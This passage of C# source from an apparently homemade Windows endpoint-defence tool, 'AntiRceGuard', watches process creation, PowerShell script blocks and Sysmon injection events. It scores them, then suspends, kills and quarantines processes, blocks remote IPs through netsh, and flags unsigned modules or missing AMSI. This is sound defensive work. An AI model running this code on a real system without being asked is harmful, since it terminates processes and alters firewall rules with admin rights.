                    catch (Exception) { }
                }

                proc.Kill();
                try { proc.WaitForExit(2000); } catch (Exception) { }
                try { proc.Dispose(); proc = null; } catch (Exception) { }
                action = "terminated";
                try { QuarantineSuspiciousFile(exePath, expectedName, pid); }
                catch (Exception ex) { Debug("QuarantineSuspiciousFile: " + ex.Message); }
                return true;
            }
            catch (Exception ex)
            {
                action = "terminate_failed:" + ex.GetType().Name;
                Debug("SafeTerminate pid " + pid + ": " + ex.Message);
                return false;
            }
            finally
            {
                try { if (proc != null) proc.Dispose(); } catch (Exception) { }
            }
        }

        static void HandleEvent(EventInfo ev)
        {
            if (_stop) return;
            int pid = ev.Pid;
            if (pid <= 4) return;

            bool protectedPid = ProtectedPids.Contains(pid);
            if (protectedPid && ev.Source != "script_block")
            {
                Debug("skip protected pid " + pid + " (" + ev.Source + ")");
                return;
            }

            string name = ev.Name ?? "";
            string cmd = Truncate(ev.CmdLine ?? "", MaxInput);
            string original = string.IsNullOrEmpty(ev.OriginalName) ? GetOriginalName(ev.ExePath) : ev.OriginalName;
            string parent = ev.ParentName;
            if (string.IsNullOrEmpty(parent) && ev.ParentPid > 0) parent = GetNameByPid(ev.ParentPid);

            Verdict v = Evaluate(name, cmd, ev.ExePath, ev.Source, original, parent);
            if (v.Score < LogThreshold) return;

            bool blockable = v.Score >= BlockThreshold;
            string hash = Sha256Short(cmd);
            string path = NormalizePath(ev.ExePath);

            int scoreSnapshot = v.Score;
            string rulesSnapshot = v.Rules;
            string sourceSnapshot = ev.Source;
            string exeSnapshot = ev.ExePath;
            string killName = name;
            DateTime killEvidence = ev.EvidenceTime;
            string action = "logged";
            bool kill = false;

            lock (Gate)
            {
                DateTime now = DateTime.UtcNow;
                if (Seen.Count > 2048)
                {
                    foreach (string key in Seen.Keys.Where(k => (now - Seen[k]).TotalSeconds > DedupSeconds).ToList())
                        Seen.Remove(key);
                }

                if (!_strict && path.Length > 0 && AllowPaths.Contains(path))
                {
                    if (blockable)
                        WriteLog(ev.Source, pid, name, Owner(ev), ev.ExePath, v.Score, v.Rules, hash, "allowlisted_path", cmd);
                    return;
                }
                if (!_strict && AllowHashes.Contains(hash))
                {
                    if (blockable)
                        WriteLog(ev.Source, pid, name, Owner(ev), ev.ExePath, v.Score, v.Rules, hash, "allowlisted_hash", cmd);
                    return;
                }
                if (!_strict && path.Length > 0 && AllowPairs.Contains(path + "|" + hash))
                {
                    if (blockable)
                        WriteLog(ev.Source, pid, name, Owner(ev), ev.ExePath, v.Score, v.Rules, hash, "allowlisted_pair", cmd);
                    return;
                }

                int previous;
                SuspectScores[pid] = SuspectScores.TryGetValue(pid, out previous)
                    ? Math.Max(previous, v.Score) : v.Score;
                SuspectSeen[pid] = DateTime.UtcNow;

                bool critical = Critical.Contains(name) && IsUnderSystem32(ev.ExePath);
                if (critical)
                {
                    bool permitted = _strict && _allowCriticalKill && v.Score >= CriticalKillScore && !_allowlistHmacFailed;
                    WriteLog(ev.Source, pid, name, Owner(ev), ev.ExePath, v.Score, v.Rules, hash,
                             permitted ? "critical_action_permitted" : "critical_skipped", cmd);
                    if (!permitted) return;
                }

                string dedup = ev.Source + ":" + pid + ":" + hash;
                if (Seen.ContainsKey(dedup) && (now - Seen[dedup]).TotalSeconds < DedupSeconds) return;
                Seen[dedup] = now;

                if (blockable && protectedPid)
                {
                    action = "protected_skip";
                }
                else if (blockable && (_active || _dryRun) && !_allowlistHmacFailed)
                {
                    if (_dryRun)
                    {
                        action = "would_terminate";
                        Interlocked.Increment(ref _terminated);
                    }
                    else
                    {
                        
                        kill = true;
                    }
                }

            }

            
            if (kill)
            {
                if (IsDevParent(parent) && !_strict)
                {
                    action = "dev_parent_skipped";
                }
                else
                {
                    string killAction;
                    SafeTerminate(pid, killName, killEvidence, out killAction);
                    action = killAction;
                    if (action == "terminated") Interlocked.Increment(ref _terminated);
                }
            }

            Interlocked.Increment(ref _alerts);
            string user = Owner(ev);

            WriteLog(sourceSnapshot, pid, killName, user, exeSnapshot, scoreSnapshot, rulesSnapshot, hash, action, cmd);

            ConsoleColor color = action == "terminated" ? ConsoleColor.Red : ConsoleColor.Yellow;
            SetColor(color);
            Console.WriteLine("[" + action.ToUpperInvariant() + "] " + sourceSnapshot + " score=" + scoreSnapshot +
                              " rules=" + rulesSnapshot + " | pid=" + pid + " | " + killName + " | " + user);
            ResetColor();
            Console.WriteLine("    " + CleanCell(cmd));
        }
        
        
        
        
        static void StartAllowlistWatcher()
        {
            try
            {
                if (!File.Exists(AllowlistPath)) return;
                if (_allowlistWatcher != null)
                {
                    try { _allowlistWatcher.EnableRaisingEvents = false; _allowlistWatcher.Dispose(); }
                    catch (Exception) { }
                    _allowlistWatcher = null;
                }
                string dir = Path.GetDirectoryName(AllowlistPath);
                _allowlistWatcher = new FileSystemWatcher(dir, Path.GetFileName(AllowlistPath));
                _allowlistWatcher.NotifyFilter = NotifyFilters.LastWrite | NotifyFilters.Size | NotifyFilters.FileName;
                _allowlistWatcher.Changed += delegate { OnAllowlistChanged(); };
                _allowlistWatcher.Created += delegate { OnAllowlistChanged(); };
                _allowlistWatcher.Renamed += delegate { OnAllowlistChanged(); };
                _allowlistWatcher.EnableRaisingEvents = true;
            }
            catch (Exception ex) { Debug("StartAllowlistWatcher: " + ex.Message); }
        }

        static void StartProcessWatcher()
        {
            
            
            
            
            try
            {
                _traceWatcher = new ManagementEventWatcher(
                    new WqlEventQuery("SELECT * FROM Win32_ProcessStartTrace"));
                _traceWatcher.EventArrived += ProcTrace_EventArrived;
                _traceWatcher.Start();
                Console.WriteLine("  Process creation watcher: ON (Win32_ProcessStartTrace, pushed)");
                return;
            }
            catch (Exception ex)
            {
                Debug("TraceWatcher: " + ex.ToString());
                Console.WriteLine("  Near-real-time trace unavailable; using 1s WMI polling.");
            }

            try
            {
                WqlEventQuery q = new WqlEventQuery(
                    "__InstanceCreationEvent",
                    new TimeSpan(0, 0, 0, 1),
                    "TargetInstance ISA 'Win32_Process'");
                _procWatcher = new ManagementEventWatcher(q);
                _procWatcher.EventArrived += ProcWatcher_EventArrived;
                _procWatcher.Start();
                Console.WriteLine("  Process creation watcher: ON (WMI polls every 1s)");
            }
            catch (Exception ex)
            {
                Debug("ProcessWatcher: " + ex.ToString());
                Console.WriteLine("  Process creation watcher: OFF (" + ex.Message + ")");
            }
        }

        static void ProcTrace_EventArrived(object sender, EventArrivedEventArgs e)
        {
            IntPtr handle = IntPtr.Zero;
            int pid = 0;
            try
            {
                ManagementBaseObject trace = e.NewEvent;
                pid = Convert.ToInt32(trace["ProcessID"]);
                int parentPid = trace["ParentProcessID"] == null ? 0 : Convert.ToInt32(trace["ParentProcessID"]);
                string name = trace["ProcessName"] == null ? "" : trace["ProcessName"].ToString();

                
                
                string cmd = "";
                string exe = "";
                try
                {
                    using (ManagementObjectSearcher s = new ManagementObjectSearcher(
                        "SELECT CommandLine, ExecutablePath FROM Win32_Process WHERE ProcessId = " + pid))
                    {
                        foreach (ManagementObject o in s.Get())
                        {
                            cmd = o["CommandLine"] == null ? "" : o["CommandLine"].ToString();
                            exe = o["ExecutablePath"] == null ? "" : o["ExecutablePath"].ToString();
                            break;
                        }
                    }
                }
                catch (Exception ex) { Debug("ProcTrace/query: " + ex.Message); }

                if (string.IsNullOrEmpty(exe))
                    exe = ResolveImagePath(pid, name);

                string parent = parentPid > 0 ? GetNameByPid(parentPid) : "";
                string original = GetOriginalName(exe);

                if (!Critical.Contains(name) && IsCandidate(name, original, exe, parent))
                    handle = SuspendProcess(pid);

                EventInfo ev = new EventInfo();
                ev.Pid = pid;
                ev.Name = name;
                ev.CmdLine = cmd;
                ev.ExePath = exe;
                ev.Source = "process_create";
                ev.ParentPid = parentPid;
                ev.ParentName = parent;
                ev.OriginalName = original;
                ev.EvidenceTime = DateTime.UtcNow;
                ev.User = GetOwnerByPid(pid);
                HandleEvent(ev);
            }
            catch (Exception ex) { Debug("ProcTraceEvent: " + ex.Message); }
            finally { ResumeAndClose(handle, pid); }
        }

        static string ResolveImagePath(int pid, string name)
        {
            try
            {
                using (Process p = Process.GetProcessById(pid))
                    return p.MainModule == null ? "" : p.MainModule.FileName;
            }
            catch (Exception) { }
            return "";
        }

        static void ProcWatcher_EventArrived(object sender, EventArrivedEventArgs e)
        {
            IntPtr handle = IntPtr.Zero;
            int pid = 0;
            try
            {
                ManagementBaseObject ti = (ManagementBaseObject)e.NewEvent["TargetInstance"];
                pid = Convert.ToInt32(ti["ProcessId"]);
                string name = ti["Name"] == null ? "" : ti["Name"].ToString();
                string cmd = ti["CommandLine"] == null ? "" : ti["CommandLine"].ToString();
                string exe = ti["ExecutablePath"] == null ? "" : ti["ExecutablePath"].ToString();
                int parentPid = ti["ParentProcessId"] == null ? 0 : Convert.ToInt32(ti["ParentProcessId"]);
                string parent = parentPid > 0 ? GetNameByPid(parentPid) : "";
                string original = GetOriginalName(exe);

                
                
                
                if (!Critical.Contains(name) && IsCandidate(name, original, exe, parent))
                    handle = SuspendProcess(pid);

                EventInfo ev = new EventInfo();
                ev.Pid = pid;
                ev.Name = name;
                ev.CmdLine = cmd;
                ev.ExePath = exe;
                ev.Source = "process_create";
                ev.ParentPid = parentPid;
                ev.ParentName = parent;
                ev.OriginalName = original;
                ev.EvidenceTime = DateTime.UtcNow;
                ev.Wmi = ti;
                ev.User = GetOwner(ti as ManagementObject);
                HandleEvent(ev);
            }
            catch (Exception ex) { Debug("ProcessEvent: " + ex.Message); }
            finally { ResumeAndClose(handle, pid); }
        }

        static string GetData(string xml, string name)
        {
            try
            {
                XDocument doc = XDocument.Parse(xml);
                foreach (XElement el in doc.Descendants())
                {
                    if (el.Name.LocalName == "Data" && (string)el.Attribute("Name") == name)
                        return el.Value;
                }
            }
            catch (Exception ex) { Debug("GetData: " + ex.Message); }
            return "";
        }

        static void StartScriptWatcher()
        {
            try
            {
                EventLogQuery q = new EventLogQuery(
                    "Microsoft-Windows-PowerShell/Operational",
                    PathType.LogName,
                    "*[System[EventID=4104]]");
                _scriptWatcher = new EventLogWatcher(q);
                _scriptWatcher.EventRecordWritten += ScriptWatcher_EventRecordWritten;
                _scriptWatcher.Enabled = true;
                Console.WriteLine(IsSblEnabled()
                    ? "  PowerShell Script Block watcher (4104): ON"
                    : "  PowerShell Script Block watcher: subscribed, but logging is OFF - no events expected");
            }
            catch (Exception ex)
            {
                Debug("ScriptWatcher: " + ex.ToString());
                Console.WriteLine("  PowerShell Script Block watcher: OFF - " + ex.Message);
            }
        }

        static void ScriptWatcher_EventRecordWritten(object sender, EventRecordWrittenEventArgs e)
        {
            try
            {
                EventLogRecord r = e.EventRecord as EventLogRecord;
                if (r == null) return;
                string xml = r.ToXml();
                string text = GetData(xml, "ScriptBlockText");
                if (string.IsNullOrEmpty(text)) return;

                string id = GetData(xml, "ScriptBlockId");
                int number = ParseInt(GetData(xml, "MessageNumber"), 1);
                int total = ParseInt(GetData(xml, "MessageTotal"), 1);
                if (id.Length == 0) id = "pid:" + (r.ProcessId.HasValue ? r.ProcessId.Value.ToString() : "0");

                string complete = null;
                lock (ScriptLock)
                {
                    ScriptBlockBuffer buf;
                    if (!ScriptBuffers.TryGetValue(id, out buf))
                    {
                        buf = new ScriptBlockBuffer();
                        ScriptBuffers[id] = buf;
                    }
                    buf.Parts[number] = text;
                    buf.Total = Math.Max(1, total);
                    buf.Seen = DateTime.UtcNow;

                    if (buf.Parts.Count >= buf.Total)
                    {
                        StringBuilder sb = new StringBuilder();
                        for (int i = 1; i <= buf.Total; i++)
                        {
                            string part;
                            if (buf.Parts.TryGetValue(i, out part)) sb.Append(part);
                        }
                        complete = sb.ToString();
                        ScriptBuffers.Remove(id);
                    }

                    if (ScriptBuffers.Count > 64)
                    {
                        DateTime cutoff = DateTime.UtcNow.AddMinutes(-5);
                        foreach (string k in ScriptBuffers.Where(p => p.Value.Seen < cutoff).Select(p => p.Key).ToList())
                            ScriptBuffers.Remove(k);
                    }
                }

                if (string.IsNullOrEmpty(complete)) return;

                EventInfo ev = new EventInfo();
                ev.Pid = r.ProcessId.HasValue ? r.ProcessId.Value : 0;
                string pname = ev.Pid > 0 ? GetNameByPid(ev.Pid) : "";
                ev.Name = string.IsNullOrEmpty(pname) ? "powershell.exe" : pname;
                ev.CmdLine = complete;
                ev.ExePath = "";
                ev.Source = "script_block";
                ev.OriginalName = ev.Name;
                ev.EvidenceTime = r.TimeCreated.HasValue ? r.TimeCreated.Value.ToUniversalTime() : DateTime.UtcNow;
                HandleEvent(ev);
            }
            catch (Exception ex) { Debug("ScriptEvent: " + ex.Message); }
        }

        static int ParseInt(string s, int fallback)
        {
            int v;
            return int.TryParse(s, out v) ? v : fallback;
        }

        static void StartSysmonWatcher()
        {
            try
            {
                EventLogQuery q = new EventLogQuery(
                    "Microsoft-Windows-Sysmon/Operational",
                    PathType.LogName,
                    "*[System[(EventID=1 or EventID=8 or EventID=10)]]");
                _sysmonWatcher = new EventLogWatcher(q);
                _sysmonWatcher.EventRecordWritten += Sysmon_EventRecordWritten;
                _sysmonWatcher.Enabled = true;
                Console.WriteLine("  Sysmon watcher (1/8/10): ON");
            }
            catch (Exception ex)
            {
                Debug("SysmonWatcher: " + ex.ToString());
                Console.WriteLine("  Sysmon watcher: OFF (install Sysmon for injection visibility)");
            }
        }

        static void Sysmon_EventRecordWritten(object sender, EventRecordWrittenEventArgs e)
        {
            try
            {
                EventLogRecord r = e.EventRecord as EventLogRecord;
                if (r == null) return;
                string xml = r.ToXml();

                if (r.Id == 1)
                {
                    int pid = ParseInt(GetData(xml, "ProcessId"), 0);
                    int ppid = ParseInt(GetData(xml, "ParentProcessId"), 0);
                    string image = GetData(xml, "Image");
                    string parentImage = GetData(xml, "ParentImage");
                    string cmd = GetData(xml, "CommandLine");
                    string original = GetData(xml, "OriginalFileName");
                    string name = string.IsNullOrEmpty(image) ? "" : Path.GetFileName(image);
                    string parent = string.IsNullOrEmpty(parentImage) ? "" : Path.GetFileName(parentImage);

                    if (!IsCandidate(name, original, image, parent)) return;   

                    IntPtr handle = IntPtr.Zero;
                    if (Critical.Contains(name) && IsUnderSystem32(image)) {  }
                    else handle = SuspendProcess(pid);

                    try
                    {
                        EventInfo ev = new EventInfo();
                        ev.Pid = pid;
                        ev.Name = name;
                        ev.CmdLine = cmd;
                        ev.ExePath = image;
                        ev.Source = "sysmon_process";
                        ev.ParentPid = ppid;
                        ev.ParentName = parent;
                        ev.OriginalName = original;
                        ev.EvidenceTime = r.TimeCreated.HasValue ? r.TimeCreated.Value.ToUniversalTime() : DateTime.UtcNow;
                        HandleEvent(ev);
                    }
                    finally { ResumeAndClose(handle, pid); }
                    return;
                }

                string src = GetData(xml, "SourceImage");
                string target = GetData(xml, "TargetImage");
                string detail = "event=" + r.Id + " source=" + src + " target=" + target;
                int sourcePid = ParseInt(GetData(xml, "SourceProcessId"), 0);
                lock (Gate)
                {
                    Interlocked.Increment(ref _alerts);
                    WriteLog("sysmon_injection", sourcePid, "injection", "", src, 4,
                             r.Id == 8 ? "create_remote_thread" : "process_access",
                             Sha256Short(detail), "logged", detail);
                }
                SetColor(ConsoleColor.Yellow);
                Console.WriteLine("[SYSMON] " + CleanCell(detail));
                ResetColor();
            }
            catch (Exception ex) { Debug("SysmonEvent: " + ex.Message); }
        }

        static void FallbackScan()
        {
            try
            {
                using (ManagementObjectSearcher searcher = new ManagementObjectSearcher(
                    "SELECT ProcessId, Name, CommandLine, ExecutablePath, ParentProcessId FROM Win32_Process WHERE " + ProcessFilter))
                {
                    foreach (ManagementObject o in searcher.Get())
                    {
                        try
                        {
                            EventInfo ev = new EventInfo();
                            ev.Pid = Convert.ToInt32(o["ProcessId"]);
                            ev.Name = o["Name"] == null ? "" : o["Name"].ToString();
                            ev.CmdLine = o["CommandLine"] == null ? "" : o["CommandLine"].ToString();
                            ev.ExePath = o["ExecutablePath"] == null ? "" : o["ExecutablePath"].ToString();
                            ev.Source = "fallback_scan";
                            ev.ParentPid = o["ParentProcessId"] == null ? 0 : Convert.ToInt32(o["ParentProcessId"]);
                            ev.EvidenceTime = DateTime.UtcNow;
                            ev.Wmi = o;
                            HandleEvent(ev);
                        }
                        catch (Exception ex) { Debug("FallbackScan/item: " + ex.Message); }
                    }
                }
            }
            catch (Exception ex) { Debug("FallbackScan: " + ex.ToString()); }
        }

        static void BuildProtectedPids()
        {
            Process me = Process.GetCurrentProcess();
            try
            {
                DateTime meStart = me.StartTime;
                ProtectedPids.Add(me.Id);
                int pid = me.Id;
                int guard = 0;
                while (guard++ < 32)
                {
                    int parent = GetParentPid(pid, meStart);
                    if (parent <= 0) break;
                    ProtectedPids.Add(parent);
                    pid = parent;
                }
            }
            catch (Exception ex) { Debug("BuildProtectedPids: " + ex.Message); }
            finally { try { me.Dispose(); } catch (Exception) { } }
        }

        
        static int GetParentPid(int pid, DateTime meStart)
        {
            try
            {
                using (ManagementObjectSearcher s = new ManagementObjectSearcher(
                    "SELECT ParentProcessId FROM Win32_Process WHERE ProcessId = " + pid))
                {
                    foreach (ManagementObject o in s.Get())
                    {
                        uint ppid = (uint)o["ParentProcessId"];
                        if (ppid == 0 || ppid == 4) return 0;
                        int pidOut = (int)ppid;
                        try
                        {
                            using (Process candidate = Process.GetProcessById(pidOut))
                            {
                                DateTime start = candidate.StartTime;
                                if (start > meStart.AddSeconds(5))
                                {
                                    Debug("GetParent: discarded reused pid " + ppid);
                                    return 0;
                                }
                            }
                        }
                        catch (Exception ex) { Debug("GetParent/StartTime: " + ex.Message); return 0; }
                        return pidOut;
                    }
                }
            }
            catch (Exception ex) { Debug("GetParent: " + ex.Message); }
            return 0;
        }

        
        
        
        [StructLayout(LayoutKind.Sequential, Pack = 1)]
        struct MibTcpRowOwnerPid
        {
            public uint State;
            public uint LocalAddr;
            public uint LocalPort;
            public uint RemoteAddr;
            public uint RemotePort;
            public uint OwningPid;
        }

        [DllImport("iphlpapi.dll", SetLastError = true)]
        static extern uint GetExtendedTcpTable(IntPtr pTcpTable, ref int pdwSize,
            bool bOrder, int ulAf, int tableClass, uint reserved);

        const int AfInet = 2;
        const int TcpTableOwnerPidAll = 5;
        const uint TcpStateEstablished = 5;

        static void StartNetworkMonitor()
        {
            _netThread = new Thread(NetworkLoop);
            _netThread.IsBackground = true;
            _netThread.Name = "AntiRceGuard.Network";
            _netThread.Start();
        }

        static void NetworkLoop()
        {
            while (!_stop)
            {
                try { ScanTcpConnections(); }
                catch (Exception ex) { Debug("NetworkLoop: " + ex.Message); }
                for (int i = 0; i < 15 && !_stop; i++) Thread.Sleep(200);
            }
        }

        static void ScanTcpConnections()
        {
            int size = 0;
            GetExtendedTcpTable(IntPtr.Zero, ref size, false, AfInet, TcpTableOwnerPidAll, 0);
            if (size < 4) return;

            IntPtr buffer = Marshal.AllocHGlobal(size);
            try
            {
                uint rc = GetExtendedTcpTable(buffer, ref size, false, AfInet, TcpTableOwnerPidAll, 0);
                if (rc != 0) return;

                int count = Marshal.ReadInt32(buffer);
                IntPtr row = IntPtr.Add(buffer, 4);
                int rowSize = Marshal.SizeOf(typeof(MibTcpRowOwnerPid));
                if (rowSize != 24)
                {
                    Debug("MIB_TCPROW_OWNER_PID size mismatch: " + rowSize);
                    return;
                }
                for (int i = 0; i < count; i++, row = IntPtr.Add(row, rowSize))
                {
                    MibTcpRowOwnerPid r = (MibTcpRowOwnerPid)Marshal.PtrToStructure(
                        row, typeof(MibTcpRowOwnerPid));
                    if (r.State != TcpStateEstablished) continue;
                    int pid = (int)r.OwningPid;
                    if (pid <= 4) continue;

                    
                    
                    byte[] addr = BitConverter.GetBytes(r.RemoteAddr);
                    Array.Reverse(addr);
                    IPAddress remote = new IPAddress(addr);
                    if (IPAddress.IsLoopback(remote)) continue;
                    string ip = remote.ToString();
                    if (ip == "0.0.0.0") continue;

                    HandleEgress(pid, ip, NetworkPort(r.RemotePort));
                }
            }
            finally { Marshal.FreeHGlobal(buffer); }
        }

        
        static int NetworkPort(uint value)
        {
            int p = (int)(value & 0xFFFF);
            return ((p & 0xFF) << 8) | ((p >> 8) & 0xFF);
        }

        // Block suspicious connections: add a firewall rule for the remote IP.
        // Only in active mode; needs admin. Does not remove existing allows.
        static bool BlockRemoteIp(string ip, string processName)
        {
            if (string.IsNullOrEmpty(ip)) return false;
            IPAddress addr;
            if (!IPAddress.TryParse(ip, out addr)) return false;
            if (IPAddress.IsLoopback(addr)) return false;
            if (ip == "0.0.0.0") return false;

            // Deduplicate: one stable rule name per remote IP, no stacking.
            string safe = ip.Replace(":", "_").Replace(".", "_").Replace("-", "_");
            string ruleOut = "AntiRceGuard-Block-" + safe + "-out";
            string ruleIn = "AntiRceGuard-Block-" + safe + "-in";
            lock (FirewallLock)
            {
                if (!BlockedRemoteIps.Add(ip)) return true;   // already blocked this session
            }

            try
            {
                if (!IsAdmin())
                {
                    WriteLog("firewall_block", 0, processName, "", "", 0,
                             "suspicious_connection_blocked", Sha256Short(ip), "firewall_block_failed",
                             "remoteip=" + ip + " process=" + processName + " reason=not_admin");
                    lock (FirewallLock) { BlockedRemoteIps.Remove(ip); }
                    return false;
                }

                string netsh = Path.Combine(Environment.SystemDirectory, "netsh.exe");
                int codeOut, codeIn;
                string outArgs = "advfirewall firewall add rule name=\"" + ruleOut + "\" " +
                    "dir=out action=block remoteip=" + ip + " enable=yes";
                string inArgs = "advfirewall firewall add rule name=\"" + ruleIn + "\" " +
                    "dir=in action=block remoteip=" + ip + " enable=yes";
                string outOutput = RunTool(netsh, outArgs, out codeOut, 8000);
                string inOutput = RunTool(netsh, inArgs, out codeIn, 8000);

                bool success = codeOut == 0 && codeIn == 0;
                if (!success)
                {
                    // Not a duplicate rule failure? Treat "already exists" as blocked.
                    string combined = (outOutput + " " + inOutput).ToLowerInvariant();
                    if (combined.Contains("already exists") || combined.Contains("alreadyexists"))
                        success = true;
                }

                WriteLog("firewall_block", 0, processName, "", "", 0,
                         "suspicious_connection_blocked", Sha256Short(ip),
                         success ? "blocked" : "firewall_block_failed",
                         "remoteip=" + ip + " process=" + processName +
                         " outCode=" + codeOut + " inCode=" + codeIn);

                if (!success)
                {
                    Debug("BlockRemoteIp netsh failed ip=" + ip +
                          " outCode=" + codeOut + " inCode=" + codeIn +
                          " out=" + outOutput.Trim() + " in=" + inOutput.Trim());
                    lock (FirewallLock) { BlockedRemoteIps.Remove(ip); }
                    return false;
                }
                return true;
            }
            catch (Exception ex)
            {
                Debug("BlockRemoteIp " + ip + ": " + ex.Message);
                lock (FirewallLock) { BlockedRemoteIps.Remove(ip); }
                return false;
            }
        }

        static void HandleEgress(int pid, string remote, int port)
        {
            if (_stop) return;
            int score;
            DateTime seen;
            string name = GetNameByPid(pid);

            lock (Gate)
            {
                if (!SuspectScores.TryGetValue(pid, out score)) score = 0;
                if (!SuspectSeen.TryGetValue(pid, out seen) ||
                    (DateTime.UtcNow - seen).TotalMinutes > 10)
                {
                    SuspectScores.Remove(pid);
                    SuspectSeen.Remove(pid);
                    score = 0;
                }
            }

            
            
            if (score < LogThreshold)
            {
                if (NetworkNames.Contains(name))
                    Debug("egress " + name + " pid=" + pid + " -> " + remote + ":" + port);
                return;
            }

            string key = pid + "|" + remote + "|" + port;
            lock (Gate)
            {
                if (NetSeen.ContainsKey(key)) return;
                NetSeen[key] = DateTime.UtcNow;
                if (NetSeen.Count > 2048)
                {
                    DateTime cutoff = DateTime.UtcNow.AddSeconds(-DedupSeconds);
                    foreach (string k in NetSeen.Keys.Where(x => NetSeen[x] < cutoff).ToList())
                        NetSeen.Remove(k);
                }
            }

            bool blockable = score >= BlockThreshold;
            string action = "egress_after_alert";
            if (blockable && ProtectedPids.Contains(pid)) action = "protected_skip";
            else if (blockable && (_active || _dryRun) && !_allowlistHmacFailed)
            {
                if (_dryRun) action = "would_terminate";
                else
                {
                    SafeTerminate(pid, name, DateTime.UtcNow, out action);
                    if (action == "terminated") Interlocked.Increment(ref _terminated);
                    if (_active && !_dryRun) BlockRemoteIp(remote, name);
                }
            }

            string detail = "remote=" + remote + ":" + port + " process=" + name + " prior_score=" + score;
            Interlocked.Increment(ref _alerts);
            WriteLog("network_egress", pid, name, GetOwnerByPid(pid), "", score,
                     "egress_from_flagged_process", Sha256Short(detail), action, detail);

            SetColor(action == "terminated" ? ConsoleColor.Red : ConsoleColor.Yellow);
            Console.WriteLine("[EGRESS] " + action + " score=" + score + " pid=" + pid + " " +
                              name + " -> " + remote + ":" + port);
            ResetColor();

            if (action == "terminated")
            {
                lock (Gate)
                {
                    SuspectScores.Remove(pid);
                    SuspectSeen.Remove(pid);
                }
            }
        }

        static void StartModuleMonitor()
        {
            _moduleThread = new Thread(ModuleLoop);
            _moduleThread.IsBackground = true;
            _moduleThread.Name = "AntiRceGuard.Modules";
            _moduleThread.Start();
        }

        static void ModuleLoop()
        {
            while (!_stop)
            {
                try { ScanModules(); }
                catch (Exception ex) { Debug("ModuleLoop: " + ex.Message); }
                for (int i = 0; i < 25 && !_stop; i++) Thread.Sleep(200);
            }
        }

        
        
        
        static void ScanModules()
        {
            int[] pids;
            lock (Gate)
            {
                DateTime now = DateTime.UtcNow;
                foreach (int dead in SuspectScores.Keys
                    .Where(p => !SuspectSeen.ContainsKey(p) ||
                                (now - SuspectSeen[p]).TotalMinutes > 10).ToList())
                {
                    SuspectScores.Remove(dead);
                    SuspectSeen.Remove(dead);
                }
                pids = SuspectScores.Where(kv => kv.Value >= 3)
                    .OrderByDescending(kv => kv.Value).Select(kv => kv.Key).Take(32).ToArray();
            }

            foreach (int pid in pids)
            {
                try
                {
                    using (Process p = Process.GetProcessById(pid))
                    {
                        string name = p.ProcessName + ".exe";
                        ProcessModuleCollection modules;
                        try { modules = p.Modules; }
                        catch (Exception) { continue; }

                        int visited = 0;
                        bool amsiLoaded = false;
                        foreach (ProcessModule m in modules)
                        {
                            if (++visited > 250) break;
                            string file;
                            try { file = m.FileName; }
                            catch (Exception) { continue; }
                            if (string.IsNullOrEmpty(file)) continue;

                            string lower = file.ToLowerInvariant();
                            if (lower.EndsWith("\\amsi.dll")) amsiLoaded = true;
                            bool writable =
                                lower.Contains("\\temp\\") ||
                                lower.Contains("\\downloads\\") ||
                                lower.Contains("\\appdata\\") ||
                                lower.Contains("\\programdata\\") ||
                                lower.Contains("\\users\\public\\");
                            if (!writable) continue;

                            string key = pid + "|" + lower;
                            lock (Gate)
                            {
                                if (ModuleSeen.ContainsKey(key)) continue;
                                ModuleSeen[key] = DateTime.UtcNow;
                                if (ModuleSeen.Count > 2048)
                                {
                                    DateTime cutoff = DateTime.UtcNow.AddSeconds(-DedupSeconds);
                                    foreach (string k in ModuleSeen.Keys.Where(x => ModuleSeen[x] < cutoff).ToList())
                                        ModuleSeen.Remove(k);
                                }
                            }

                            if (IsTrustedSigned(file)) continue;
                            string detail = "module=" + file + " process=" + name;
                            Interlocked.Increment(ref _alerts);
                            WriteLog("module_load", pid, name, GetOwnerByPid(pid), file, 4,
                                     "unsigned_module_user_writable", Sha256Short(detail),
                                     "logged", detail);
                            SetColor(ConsoleColor.Yellow);
                            Console.WriteLine("[MODULE] unsigned module in writable path: " + file +
                                              " pid=" + pid + " " + name);
                            ResetColor();
                        }

                        CheckAmsiLoaded(p, pid, name, amsiLoaded);
                    }
                }
                catch (Exception ex) { Debug("ModuleScan/" + pid + ": " + ex.Message); }
            }
        }

        
        
        
        static void CheckAmsiLoaded(Process p, int pid, string name, bool amsiLoaded)
        {
            if (amsiLoaded) return;
            if (!PowerShell.Any(x => x.Equals(name, StringComparison.OrdinalIgnoreCase))) return;

            TimeSpan age;
            try { age = DateTime.Now - p.StartTime; }
            catch (Exception) { age = TimeSpan.FromSeconds(10); }
            if (age.TotalSeconds < 3) return;

            string key = pid + "|amsi-missing";
            lock (Gate)
            {
                if (ModuleSeen.ContainsKey(key)) return;
                ModuleSeen[key] = DateTime.UtcNow;
            }

            string detail = "process=" + name + " amsi.dll not loaded";
            Interlocked.Increment(ref _alerts);
            WriteLog("amsi_integrity", pid, name, GetOwnerByPid(pid), "", 4,
                     "amsi_not_loaded", Sha256Short(detail), "logged", detail);
            SetColor(ConsoleColor.Yellow);
            Console.WriteLine("[AMSI] " + name + " pid=" + pid + " has no amsi.dll loaded");
            ResetColor();
        }

        
        
        
        static void RunPostureAudit(bool quiet)
        {
            string snapshot = PostureSnapshot();
            AppendPosture(snapshot);
            if (quiet) return;

            Console.WriteLine("  Posture: " + snapshot);
            if (snapshot.IndexOf("SBL=on", StringComparison.OrdinalIgnoreCase) < 0)
                Console.WriteLine("  WARNING: Script Block Logging is off - 4104 detections will stay silent.");
            if (snapshot.IndexOf("AMSI=on", StringComparison.OrdinalIgnoreCase) < 0)
                Console.WriteLine("  WARNING: AMSI looks disabled or missing.");
            if (snapshot.IndexOf("ASR=0/", StringComparison.OrdinalIgnoreCase) >= 0)
                Console.WriteLine("  WARNING: no Defender ASR rules are in block mode.");
        }

        static string PostureSnapshot()
        {
            int block, audit;
            CountAsr(out block, out audit);
            return
                "SBL=" + (IsSblEnabled() ? "on" : "off") +
                " AMSI=" + (AmsiEnabled() ? "on" : "off") +
                " RTP=" + (DefenderRtpEnabled() ? "on" : "off") +
                " ASR=" + block + "/" + (block + audit) +
                " WDAC=" + (WdacPresent() ? "present" : "absent") +
                " SYSMON=" + SysmonState();
        }

        static void CountAsr(out int block, out int audit)
        {
            block = 0;
            audit = 0;
            string[] paths =
            {
                @"SOFTWARE\Microsoft\Windows Defender\Windows Defender Exploit Guard\ASR\Rules",
                @"SOFTWARE\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\ASR\Rules"
            };
            HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            foreach (string path in paths)
            {
                try
                {
